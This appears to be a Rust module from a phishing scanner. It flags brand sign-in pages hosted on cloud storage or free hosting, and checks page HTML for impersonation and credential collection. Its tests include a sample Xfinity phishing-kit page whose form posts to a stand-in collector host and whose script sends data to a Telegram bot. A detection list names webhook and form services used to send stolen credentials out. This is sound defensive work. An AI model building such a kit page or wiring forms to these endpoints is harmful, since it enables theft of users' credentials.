//! Phishing pages that hide on someone else's infrastructure.
//!
//! A large share of phishing is not on a look-alike domain at all. The kit is
//! uploaded as a single HTML file to a cloud storage bucket (Backblaze B2,
//! Amazon S3, Google Cloud Storage, Azure Blob, Cloudflare R2, IPFS
//! gateways…) or to a free site builder, so the address belongs to a
//! reputable provider and domain checks see nothing wrong:
//!
//! `https://f005.backblazeb2.com/file/<bucket>/SignintoXfinity.html`
//!
//! What gives it away is the combination: a raw page file on a storage
//! service, whose name is a brand plus a sign-in word. Real companies do not
//! serve their sign-in page as a file in a storage bucket.
//!
//! When the page is still online its content is checked too: a password form
//! that presents itself as a brand on a site that isn't the brand's, and
//! credentials sent to another site or to a messaging/form service (phishing
//! kits commonly post what victims type to a Telegram bot).
//!
//! Everything here reads the URL or the fetched HTML; nothing is executed.

use std::sync::LazyLock;

use regex::Regex;

use super::url_scanner::{brand_named_in, PhishingIndicator, PhishingIndicatorType};
use super::ThreatLevel;

/// Cloud storage services: they serve files, not websites. An HTML page
/// stored there is unusual, and a sign-in page there is a phishing kit.
/// Matched as a host suffix, or by the rules in [`storage_provider`].
pub(crate) const STORAGE_SUFFIXES: &[(&str, &str)] = &[
    ("backblazeb2.com", "Backblaze B2"),
    ("storage.googleapis.com", "Google Cloud Storage"),
    ("firebasestorage.googleapis.com", "Firebase Storage"),
    ("storage.cloud.google.com", "Google Cloud Storage"),
    ("blob.core.windows.net", "Azure Blob Storage"),
    ("web.core.windows.net", "Azure Storage static website"),
    ("r2.dev", "Cloudflare R2"),
    ("digitaloceanspaces.com", "DigitalOcean Spaces"),
    ("linodeobjects.com", "Linode Object Storage"),
    ("wasabisys.com", "Wasabi"),
    ("myqcloud.com", "Tencent Cloud Object Storage"),
    ("aliyuncs.com", "Alibaba Cloud OSS"),
    ("cloudflare-ipfs.com", "an IPFS gateway"),
    ("ipfs.io", "an IPFS gateway"),
    ("dweb.link", "an IPFS gateway"),
    ("w3s.link", "an IPFS gateway"),
    ("nftstorage.link", "an IPFS gateway"),
    ("mypinata.cloud", "an IPFS gateway"),
    ("gateway.pinata.cloud", "an IPFS gateway"),
    ("4everland.io", "an IPFS gateway"),
    ("fleek.co", "an IPFS gateway"),
];

/// Free hosting and site builders. Plenty of genuine sites live here, so a
/// page here is suspicious only when it also names a brand and asks to sign in.
pub(crate) const FREE_HOST_SUFFIXES: &[(&str, &str)] = &[
    ("github.io", "GitHub Pages"),
    ("pages.dev", "Cloudflare Pages"),
    ("workers.dev", "Cloudflare Workers"),
    ("netlify.app", "Netlify"),
    ("vercel.app", "Vercel"),
    ("web.app", "Firebase Hosting"),
    ("firebaseapp.com", "Firebase Hosting"),
    ("glitch.me", "Glitch"),
    ("onrender.com", "Render"),
    ("herokuapp.com", "Heroku"),
    ("azurewebsites.net", "Azure App Service"),
    ("weebly.com", "Weebly"),
    ("weeblysite.com", "Weebly"),
    ("wixsite.com", "Wix"),
    ("blogspot.com", "Blogger"),
    ("webflow.io", "Webflow"),
    ("godaddysites.com", "GoDaddy Websites"),
    ("square.site", "Square Online"),
    ("framer.website", "Framer"),
    ("framer.app", "Framer"),
    ("framer.ai", "Framer"),
    ("systeme.io", "Systeme.io"),
    ("replit.app", "Replit"),
    ("repl.co", "Replit"),
    ("surge.sh", "Surge"),
    ("000webhostapp.com", "000webhost"),
    ("notion.site", "Notion"),
    ("gitbook.io", "GitBook"),
    ("jimdosite.com", "Jimdo"),
    ("yolasite.com", "Yola"),
    ("mystrikingly.com", "Strikingly"),
    ("carrd.co", "Carrd"),
    ("translate.goog", "the Google Translate proxy"),
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HostKind {
    /// Cloud file storage; the provider's name.
    Storage(&'static str),
    /// Free hosting or a site builder; the provider's name.
    FreeHost(&'static str),
}

fn has_suffix(host: &str, suffix: &str) -> bool {
    host == suffix || host.ends_with(&format!(".{suffix}"))
}

/// Which kind of shared hosting the host is, if any.
pub fn hosting_kind(host: &str) -> Option<HostKind> {
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if let Some(name) = storage_provider(&host) {
        return Some(HostKind::Storage(name));
    }
    FREE_HOST_SUFFIXES
        .iter()
        .find(|(suffix, _)| has_suffix(&host, suffix))
        .map(|(_, name)| HostKind::FreeHost(name))
}

fn storage_provider(host: &str) -> Option<&'static str> {
    if let Some((_, name)) = STORAGE_SUFFIXES
        .iter()
        .find(|(suffix, _)| has_suffix(host, suffix))
    {
        return Some(name);
    }
    // Amazon S3: s3.amazonaws.com, bucket.s3.amazonaws.com,
    // bucket.s3.eu-west-1.amazonaws.com, bucket.s3-website-us-east-1….
    if has_suffix(host, "amazonaws.com")
        && host
            .split('.')
            .any(|label| label == "s3" || label.starts_with("s3-"))
    {
        return Some("Amazon S3");
    }
    // Oracle Cloud Object Storage.
    if has_suffix(host, "oraclecloud.com") && host.starts_with("objectstorage.") {
        return Some("Oracle Cloud Object Storage");
    }
    None
}

/// Undo percent-encoding (`%20`, `%2F`); invalid sequences are kept as-is.
fn percent_decode(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let Ok(byte) = u8::from_str_radix(&input[i + 1..i + 3], 16) {
                out.push(byte);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Words a sign-in or payment lure uses, compared with separators removed
/// ("Sign-In" and "sign_in" are "signin").
const LOGIN_WORDS: &[&str] = &[
    "signin",
    "login",
    "logon",
    "verif",
    "authenticat",
    "account",
    "password",
    "passwd",
    "webmail",
    "secure",
    "unlock",
    "recover",
    "billing",
    "payment",
    "invoice",
    "wallet",
    "validate",
];

/// The first sign-in word in `text` (already lower-case, separators removed).
fn login_word(text: &str) -> Option<&'static str> {
    LOGIN_WORDS.iter().copied().find(|word| text.contains(word))
}

/// The page-like file extension of the last path segment, if any. Storage
/// services serve files; these are the ones a browser renders as a page.
fn page_extension(path: &str) -> Option<&'static str> {
    let last = path.rsplit('/').next().unwrap_or("").to_ascii_lowercase();
    ["html", "htm", "shtml", "xhtml", "svg", "mht", "mhtml"]
        .into_iter()
        .find(|ext| last.ends_with(&format!(".{ext}")))
}

/// Checks the address alone: a sign-in page for a brand, served from cloud
/// storage or free hosting.
pub fn hosted_phishing_page(host: &str, path: &str) -> Option<PhishingIndicator> {
    let kind = hosting_kind(host)?;
    let decoded = percent_decode(path).to_ascii_lowercase();
    let compact: String = decoded
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '/' || *c == '.')
        .collect();
    let brand = brand_named_in(&decoded);
    let login = login_word(&compact);

    let (severity, description) = match kind {
        HostKind::Storage(provider) => {
            let file = page_extension(path)?;
            match (brand, login) {
                (Some(brand), Some(_)) => (
                    ThreatLevel::Critical,
                    format!(
                        "A {brand} sign-in page stored as an .{file} file on {provider}, a cloud storage service. {brand} doesn't serve its sign-in pages from there: this is how phishing kits are put online"
                    ),
                ),
                (Some(brand), None) => (
                    ThreatLevel::High,
                    format!(
                        "A web page named after {brand}, stored as an .{file} file on {provider}, a cloud storage service rather than {brand}'s own site"
                    ),
                ),
                (None, Some(word)) => (
                    ThreatLevel::High,
                    format!(
                        "A sign-in page (\"{word}\" in its name) stored as an .{file} file on {provider}, a cloud storage service rather than a website"
                    ),
                ),
                // Static pages on storage are unusual but legitimate: one
                // warning point, not a verdict.
                (None, None) => (
                    ThreatLevel::Medium,
                    format!(
                        "A web page served as an .{file} file from {provider}, a cloud storage service"
                    ),
                ),
            }
        }
        HostKind::FreeHost(provider) => match (brand, login) {
            (Some(brand), Some(word)) => (
                ThreatLevel::High,
                format!(
                    "A page on {provider} free hosting named after {brand} with \"{word}\" in its address. {brand}'s real sign-in is on its own site"
                ),
            ),
            _ => return None,
        },
    };
    Some(PhishingIndicator {
        indicator_type: PhishingIndicatorType::HostedPhishingPage,
        description,
        severity,
    })
}

// ───────────────────────────── Page content ─────────────────────────────

/// Services phishing kits post stolen credentials to. A sign-in form never
/// legitimately sends a password to a chat bot or a form-to-email service.
const EXFIL_SERVICES: &[(&str, &str)] = &[
    ("api.telegram.org/bot", "a Telegram bot"),
    ("discord.com/api/webhooks", "a Discord webhook"),
    ("discordapp.com/api/webhooks", "a Discord webhook"),
    ("formspree.io/f/", "Formspree, a form-to-email service"),
    ("formsubmit.co/", "FormSubmit, a form-to-email service"),
    ("getform.io/f/", "Getform, a form-to-email service"),
    ("submit-form.com/", "Formspark, a form-to-email service"),
    ("api.web3forms.com", "Web3Forms, a form-to-email service"),
    ("api.emailjs.com", "EmailJS, an email-sending service"),
    ("script.google.com/macros/s/", "a Google Apps Script"),
    ("hooks.slack.com/services", "a Slack webhook"),
    ("webhook.site/", "webhook.site, a request catcher"),
    ("pipedream.net", "a Pipedream endpoint"),
];

static TITLE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)<title[^>]*>(.*?)</title>").unwrap());
static SITE_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<meta[^>]+(?:property|name)\s*=\s*["'](?:og:site_name|og:title|application-name)["'][^>]*content\s*=\s*["']([^"']*)["']"#)
        .unwrap()
});
static HEADING: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)<h1[^>]*>(.*?)</h1>").unwrap());
/// "Sign in with Google", "Continue using Microsoft": a sign-in option the
/// site offers, not the site claiming to be that brand.
static SIGN_IN_WITH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:with|using|via|through|by)\s+(?:your\s+)?[a-z0-9]+").unwrap()
});
static FORM_ACTION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<form\b[^>]*\baction\s*=\s*["']\s*(https?://[^"'\s>]+)"#).unwrap()
});
static TAG: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"<[^>]*>").unwrap());

/// What a page says it is, and where its forms send what is typed.
#[derive(Debug, Clone, Default, PartialEq, serde::Serialize, serde::Deserialize)]
pub struct PageSignals {
    /// A brand the page presents itself as (title, site name, top heading).
    pub presents_as: Option<String>,
    /// Hosts other than the page's own that a form posts to.
    pub foreign_form_hosts: Vec<String>,
    /// Credential-collection services the page sends data to.
    pub exfil_services: Vec<String>,
}

/// Read the signals out of a page's HTML. `page_host` is the host it was
/// served from.
pub fn page_signals(html: &str, page_host: &str) -> PageSignals {
    let head = &html[..floor_char_boundary(html, 256 * 1024)];
    let mut identity = String::new();
    for re in [&*TITLE, &*SITE_NAME, &*HEADING] {
        for cap in re.captures_iter(head).take(3) {
            identity.push_str(&TAG.replace_all(&cap[1], " "));
            identity.push(' ');
        }
    }
    let identity = SIGN_IN_WITH
        .replace_all(&identity, " ")
        .to_ascii_lowercase();

    let page_host = page_host.trim_end_matches('.').to_ascii_lowercase();
    let mut foreign_form_hosts: Vec<String> = FORM_ACTION
        .captures_iter(head)
        .filter_map(|cap| url::Url::parse(&cap[1]).ok())
        .filter_map(|u| u.host_str().map(|h| h.to_ascii_lowercase()))
        .filter(|h| !same_site(h, &page_host))
        .collect();
    foreign_form_hosts.sort();
    foreign_form_hosts.dedup();

    let lower = html[..floor_char_boundary(html, 1024 * 1024)].to_ascii_lowercase();
    let exfil_services = EXFIL_SERVICES
        .iter()
        .filter(|(needle, _)| lower.contains(needle))
        .map(|(_, name)| name.to_string())
        .collect();

    PageSignals {
        presents_as: brand_named_in(&identity).map(str::to_string),
        foreign_form_hosts,
        exfil_services,
    }
}

fn floor_char_boundary(s: &str, max: usize) -> usize {
    if s.len() <= max {
        return s.len();
    }
    let mut i = max;
    while !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

/// Same site, roughly: one host is the other or under it, or they share the
/// last two labels.
fn same_site(a: &str, b: &str) -> bool {
    let base = |h: &str| {
        let labels: Vec<&str> = h.split('.').collect();
        labels[labels.len().saturating_sub(2)..].join(".")
    };
    a == b || a.ends_with(&format!(".{b}")) || b.ends_with(&format!(".{a}")) || base(a) == base(b)
}

/// One finding from a page's content: (severity, title, description).
pub type PageFinding = (ThreatLevel, String, String);

/// Findings from a fetched page that asks for a password. `brand_owns(brand)`
/// says whether the page's host is that brand's own site.
pub fn password_page_findings(
    signals: &PageSignals,
    host_kind: Option<HostKind>,
    brand_owns: impl Fn(&str) -> bool,
) -> Vec<PageFinding> {
    let mut findings = Vec::new();
    if let Some(service) = signals.exfil_services.first() {
        findings.push((
            ThreatLevel::Critical,
            "Password page sends data to a collection service".to_string(),
            format!(
                "The page asks for a password and contains code that sends data to {service}. Genuine sign-in pages never do this; phishing kits use it to collect what victims type"
            ),
        ));
    }
    if let Some(brand) = signals.presents_as.as_deref().filter(|b| !brand_owns(b)) {
        let (severity, where_) = match host_kind {
            Some(HostKind::Storage(provider)) | Some(HostKind::FreeHost(provider)) => (
                ThreatLevel::Critical,
                format!(" It is hosted on {provider}."),
            ),
            None => (ThreatLevel::High, String::new()),
        };
        findings.push((
            severity,
            format!("Password page imitates {brand}"),
            format!(
                "The page presents itself as {brand} and asks for a password, but the site isn't {brand}'s.{where_}"
            ),
        ));
    }
    if let Some(other) = signals.foreign_form_hosts.first() {
        findings.push((
            ThreatLevel::High,
            "Password form sends to another site".to_string(),
            format!(
                "The sign-in form on this page posts what you type to {other}, a different site"
            ),
        ));
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sev(url: &str) -> Option<ThreatLevel> {
        let u = url::Url::parse(url).unwrap();
        hosted_phishing_page(u.host_str().unwrap(), u.path()).map(|i| i.severity)
    }

    #[test]
    fn the_reported_backblaze_kit_is_malicious_from_its_address_alone() {
        let u = url::Url::parse("https://f005.backblazeb2.com/file/limbyss/SignintoXfinity.html")
            .unwrap();
        let found = hosted_phishing_page(u.host_str().unwrap(), u.path()).unwrap();
        assert_eq!(found.severity, ThreatLevel::Critical);
        assert!(
            found.description.contains("xfinity"),
            "{}",
            found.description
        );
        assert!(found.description.contains("Backblaze B2"));
    }

    #[test]
    fn storage_hosted_sign_in_pages_are_caught_across_providers() {
        for url in [
            "https://my-bucket.s3.amazonaws.com/office365/login.html",
            "https://s3.eu-west-1.amazonaws.com/x/Microsoft%20Sign%20In.htm",
            "https://storage.googleapis.com/abc123/paypal-verify.html",
            "https://firebasestorage.googleapis.com/v0/b/x.appspot.com/o/docusign-invoice.html",
            "https://acct.blob.core.windows.net/web/sharepoint_login.html",
            "https://pub-123abc.r2.dev/Netflix-Billing-Update.html",
            "https://bafybeigd.ipfs.dweb.link/wellsfargo-signin.html",
            "https://f004.backblazeb2.com/file/x/Coinbase%20Login.shtml",
        ] {
            assert_eq!(sev(url), Some(ThreatLevel::Critical), "{url}");
        }
    }

    #[test]
    fn weaker_storage_signals_are_suspicious_or_a_warning() {
        assert_eq!(
            sev("https://bucket.s3.amazonaws.com/secure-login.html"),
            Some(ThreatLevel::High)
        );
        assert_eq!(
            sev("https://bucket.s3.amazonaws.com/paypal.html"),
            Some(ThreatLevel::High)
        );
        assert_eq!(
            sev("https://bucket.s3.amazonaws.com/index.html"),
            Some(ThreatLevel::Medium)
        );
    }

    #[test]
    fn ordinary_files_and_sites_are_left_alone() {
        for url in [
            // Files that aren't pages.
            "https://f005.backblazeb2.com/file/backups/paypal-login-export.csv",
            "https://bucket.s3.amazonaws.com/releases/app-v2.zip",
            "https://storage.googleapis.com/chrome-for-testing/chrome-linux64.zip",
            "https://pub-1.r2.dev/logo.png",
            // Free hosting without a brand-plus-sign-in name.
            "https://myproject.github.io/login.html",
            "https://docs.example.pages.dev/account/settings",
            "https://acme.netlify.app/",
            // Not shared hosting at all.
            "https://www.paypal.com/signin",
            "https://example.com/paypal-login.html",
            "https://github.com/paypal/paypal-checkout-components",
        ] {
            assert!(sev(url).is_none(), "{url}");
        }
    }

    #[test]
    fn free_hosts_need_a_brand_and_a_sign_in_word() {
        assert_eq!(
            sev("https://random-name.pages.dev/microsoft-login/"),
            Some(ThreatLevel::High)
        );
        assert_eq!(
            sev("https://abc.weebly.com/netflix-account-verify.html"),
            Some(ThreatLevel::High)
        );
        assert!(sev("https://abc.weebly.com/netflix-review.html").is_none());
    }

    #[test]
    fn hosting_is_classified_by_suffix_not_substring() {
        assert_eq!(
            hosting_kind("f005.backblazeb2.com"),
            Some(HostKind::Storage("Backblaze B2"))
        );
        assert_eq!(
            hosting_kind("b.s3.us-east-2.amazonaws.com"),
            Some(HostKind::Storage("Amazon S3"))
        );
        assert_eq!(hosting_kind("ec2-1-2-3-4.compute-1.amazonaws.com"), None);
        assert_eq!(hosting_kind("backblazeb2.com.evil.example"), None);
        assert_eq!(hosting_kind("notgithub.io.example"), None);
        assert_eq!(
            hosting_kind("user.github.io"),
            Some(HostKind::FreeHost("GitHub Pages"))
        );
    }

    const KIT: &str = r#"<!doctype html><html><head><title>Sign in to Xfinity</title>
        <meta property="og:site_name" content="Xfinity"></head><body>
        <h1>Sign in with your Xfinity ID</h1>
        <form id="f" action="https://collector.example-bad.net/post.php" method="post">
          <input name="user"><input type="password" name="pass"><button>Sign in</button>
        </form>
        <script>fetch("https://api.telegram.org/bot123:AA/sendMessage", {method:"POST"})</script>
        </body></html>"#;

    #[test]
    fn a_live_kit_is_caught_by_what_it_says_and_where_it_sends() {
        let signals = page_signals(KIT, "f005.backblazeb2.com");
        assert_eq!(signals.presents_as.as_deref(), Some("xfinity"));
        assert_eq!(
            signals.foreign_form_hosts,
            vec!["collector.example-bad.net"]
        );
        assert_eq!(signals.exfil_services, vec!["a Telegram bot"]);

        let found =
            password_page_findings(&signals, hosting_kind("f005.backblazeb2.com"), |_| false);
        let titles: Vec<&str> = found.iter().map(|f| f.1.as_str()).collect();
        assert_eq!(
            titles,
            vec![
                "Password page sends data to a collection service",
                "Password page imitates xfinity",
                "Password form sends to another site"
            ]
        );
        assert!(found.iter().take(2).all(|f| f.0 == ThreatLevel::Critical));
    }

    #[test]
    fn a_brands_own_login_page_is_not_flagged() {
        let page = r#"<html><head><title>Sign in to Xfinity</title></head><body>
            <form action="https://login.xfinity.com/login" method="post">
            <input type="password"></form></body></html>"#;
        let signals = page_signals(page, "login.xfinity.com");
        assert!(signals.foreign_form_hosts.is_empty());
        assert!(signals.exfil_services.is_empty());
        let found = password_page_findings(&signals, None, |b| b == "xfinity");
        assert!(found.is_empty(), "{found:?}");
    }

    #[test]
    fn a_site_with_a_social_login_button_is_not_imitating_anyone() {
        // "Continue with Google" is in the body, not the page's identity.
        let page = r#"<html><head><title>Acme Projects - Log in</title></head><body>
            <h1>Welcome back</h1><a href="/oauth/google">Continue with Google</a>
            <form action="/session"><input type="password"></form></body></html>"#;
        assert_eq!(
            page_signals(page, "app.acme.example"),
            PageSignals::default()
        );
    }

    #[test]
    fn offering_another_brands_sign_in_is_not_imitating_it() {
        for page in [
            r#"<html><head><title>Sign in with Google | Acme</title></head><body>
               <form><input type="password"></form></body></html>"#,
            r#"<html><head><title>Acme</title></head><body>
               <h1>Log in using Microsoft</h1><form><input type="password"></form></body></html>"#,
        ] {
            assert_eq!(
                page_signals(page, "app.acme.example").presents_as,
                None,
                "{page}"
            );
        }
        // A kit that only *says* "with your Xfinity ID" still names Xfinity
        // in its title.
        assert_eq!(
            page_signals(KIT, "x.example").presents_as.as_deref(),
            Some("xfinity")
        );
    }

    #[test]
    fn same_site_form_targets_are_not_foreign() {
        let page =
            r#"<form action="https://auth.acme.example/login"><input type="password"></form>"#;
        assert!(page_signals(page, "www.acme.example")
            .foreign_form_hosts
            .is_empty());
    }
}

#[cfg(test)]
mod corpus_tests {
    /// Content checks over saved pages. `VERDYX_PAGE_DIR` holds the HTML
    /// files and an `index.txt` of "<file> <host>" lines.
    #[test]
    #[ignore]
    fn page_corpus() {
        let Ok(dir) = std::env::var("VERDYX_PAGE_DIR") else {
            return;
        };
        let index = std::fs::read_to_string(format!("{dir}/index.txt")).unwrap();
        let (mut pages, mut with_password, mut flagged) = (0, 0, 0);
        for line in index.lines() {
            let Some((file, host)) = line.split_once(' ') else {
                continue;
            };
            let Ok(bytes) = std::fs::read(format!("{dir}/{file}")) else {
                continue;
            };
            let html = String::from_utf8_lossy(&bytes);
            pages += 1;
            let lower = html.to_ascii_lowercase();
            let password = lower.contains("type=\"password\"") || lower.contains("type='password'");
            let signals = super::page_signals(&html, host);
            let found =
                super::password_page_findings(&signals, super::hosting_kind(host), |_| false);
            if password {
                with_password += 1;
                if !found.is_empty() {
                    flagged += 1;
                }
            }
            println!(
                "{file} {host} password={password} brand={:?} exfil={:?} foreign={:?}",
                signals.presents_as, signals.exfil_services, signals.foreign_form_hosts
            );
        }
        println!(
            "{pages} pages, {with_password} with a password field, {flagged} of those flagged"
        );
    }
}
